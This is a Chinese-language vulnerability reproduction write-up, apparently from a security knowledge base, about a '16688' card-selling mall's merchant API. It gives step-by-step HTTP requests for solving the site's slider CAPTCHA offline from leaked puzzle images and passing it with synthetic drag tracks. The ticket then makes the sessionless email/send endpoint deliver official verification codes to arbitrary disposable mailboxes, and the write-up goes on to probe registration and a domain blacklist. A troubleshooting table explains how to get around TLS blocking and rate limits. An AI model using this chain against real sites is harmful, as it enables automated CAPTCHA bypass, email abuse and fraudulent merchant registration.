# 16688 商家端 /merchantApi/email/send 任意收件人验证码投递

## 0. 一句话结论

`POST /merchantApi/email/send` 零 Cookie、零会话可达；唯一前置 ticket 由自研滑块 `captchaStart → captchaCheck` 签发，而滑块素材（完整背景图 + alpha 拼图块 + 全部几何参数）零鉴权下发、可离线求解，ticket 可 100% 程序化换出。ticket 到手后，收件地址完全由请求体 `email` 参数控制——用两个独立自建一次性信箱分别实测收到 16688 官方发来的 6 位注册验证码。等于把「商家账号注册/找回」的邮箱验证码投递面完全交给匿名调用方。

## 1. 前置条件

- 目标为 16688 系发卡商城（秋风发卡同源，商家端 `/merchantApi/*`，Vue SPA）。
- 零账号 / 零 Cookie / 零 ticket。
- 通道：该域 curl 直连在部分出口恒 TLS eof；用 **Python ssl 裸 socket（不设 ALPN）** 经 CONNECT 出口，或 `curl -sk --noproxy '*'`。
- `captchaStart` 与 `captchaCheck` 必须在**同一条 TLS keep-alive 连接**上（challenge 与连接绑定）。
- 一个能收信的自建一次性信箱（mail.tm 的 fldubai.com、maildrop.cc 等；maildrop.cc 可用 GraphQL 读件）。
- 串行发包，间隔 ≥2.7s（该域对突发敏感，会回 520）。

## 2. 复现步骤

### 2.1 自检 + 取挑战

```http
POST /adminApi/auth/cryptoConfig HTTP/1.1
Host: www.<target>
Content-Type: application/json

{}
```

期望 200 / `{"code":1,"data":{"enabled":1,"kid":"...","alg":"RSA-OAEP-256+AES-256-GCM","public_key":"..."}}`，证明通道可用、出口不被 520 拦截。

```http
POST /merchantApi/Common/captchaStart HTTP/1.1
Host: www.<target>
Content-Type: application/json

{}
```

期望 200 / 约 15KB：
`{"code":1,"msg":"success","data":{"challengeId":"<32位hex>","boardWidth":300,"boardHeight":150,"pieceSize":52,"pieceTop":39,"background":"data:image/png;base64,...","piece":"data:image/png;base64,..."}}`

即滑块**原图与 alpha 拼图块全量下发**，没有任何噪点/混淆处理。

### 2.2 离线求缺口 x（零发包）

对 `background` 与 `piece` 做两路独立求解，双法同点即高置信：

- 法 A：灰度梯度归一化互相关（NCC），实测 corr=0.8017 → x=166
- 法 B：梯度幅值 Jaccard，实测 jac=0.6667 → x=166

单法命中也可用；双法同点用于排除纹理误匹配。

### 2.3 同一 keep-alive 连接换 ticket

```http
POST /merchantApi/Common/captchaCheck HTTP/1.1
Host: www.<target>
Content-Type: application/json

{"challengeId":"<challengeId>","slideX":166,"track":[{"t":1794468711000,"x":0},{"t":...,"x":...},...,{"t":1794468712000,"x":166}]}
```

- `track` 用 20~30 个点、ease-out 速度曲线，`t` 用真实 epoch 毫秒；实测 3/3 一次通过。
- 期望 200 / `{"code":1,"msg":"success","time":...,"data":{"ticket":"<32字符>"}}`。
- ticket 一次性，复用第二次被拒。

### 2.4 发码（核心判据）

```http
POST /merchantApi/email/send HTTP/1.1
Host: www.<target>
Content-Type: application/json
Cookie: （无）

{"event":"register","ticket":"<32字符>","email":"<自建信箱>"}
```

期望 200 / 约 61B：`{"code":1,"msg":"发送成功","time":...,"data":null}`。
对照：无 ticket / 错 ticket 时回 56B「请先登录！」或人机验证失败文案，不进入发信分支。

### 2.5 投递实证

到自建信箱读件：主题「您的验证码是：XXXXXX」，From `notice@mail.<target>`，正文「验证码有效期为 5分钟」。
换第二个一次性邮箱域重复 2.4，收到另一枚不同验证码 → 证明收件人由调用方 `email` 参数决定，而非账号绑定地址。

### 2.6 注册链判活与邮箱域黑名单

```http
POST /merchantApi/Auth/register HTTP/1.1
Host: www.<target>
Content-Type: application/json

{"email":"<自建信箱>","email_code":"<真码>","password":"<自定口令>","repeat_password":"<同>"}
```

三档判据：

- `{"code":0,"msg":"邮箱验证码不正确"}` → 码与邮箱不匹配（如把 A 箱的码配 B 箱地址）
- `{"code":0,"msg":"商户已封禁EBlack"}` → 码校验已通过，卡在邮箱**域**黑名单（EBlack）
- 成功 → 进入建号后续

无意义码探针（`000000`）对任意未被 EBlack 的域都回「邮箱验证码不正确」，可用来区分「域被黑名单」与「码错」。

## 3. 判据汇总

1. `captchaStart` 返回含 base64 原图与拼图块的 15KB 包 → 人机闸门素材面完全暴露。
2. `captchaCheck` 返回 32 字符 ticket → 合成轨迹可过（3/3）。
3. 零 Cookie `email/send` 返回 61B「发送成功」而非 56B「请先登录！」→ 无会话守卫。
4. 两个独立域名信箱都收到官方 6 位码 → 收件人可控成立。
5. 真实码 + 被黑名单域回「商户已封禁EBlack」；同码 + 未注册 gmail 回「邮箱验证码不正确」→ 码按邮箱绑定，EBlack 在码校验之后。

## 4. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| curl 恒 TLS eof / 000 | 出口对该域做 TLS 差别对待；改用 Python ssl 裸 socket 不设 ALPN，或换出口 |
| 520 | 发包过快；串行 ≥2.7s，降低频率 |
| captchaCheck 回验证失败 | challenge 与 check 不在同一 TLS 连接；或 slideX 偏 1~2px；或 track 点太少/时间戳是伪造的常量 |
| 发码回 56B「请先登录！」 | ticket 缺失/过期/复用；重新走 2.1~2.3 |
| 一直收不到信 | 邮箱域被目标 EBlack；换域先做无意义码探针确认「邮箱验证码不正确」 |
| 注册回「邮箱验证码不正确」 | 码与 email 不绑定（用了别的箱的码），或码已过 5 分钟 |

## 5. 边界与未完成项

- **已证**：零会话发码、任意收件人、滑块离线程序化过闸、官方真码投递到两个独立域。
- **未证/未完成**：maildrop.cc / sharklasers.com 经探针确认未被 EBlack，但带真码的注册请求因预算未发出，**未取得 merchant 会话**；EBlack 域名单仅抽样两域，未枚举。
- 本能力上限是「把任意邮箱变成商户注册/找回验证码的收码端」+「自动化前置」，不等于直接接管既有商户。
- 同类同源自研滑块的商家端登录绕过另见 kb#28194（同一 captchaStart/captchaCheck 机制、不同利用点）。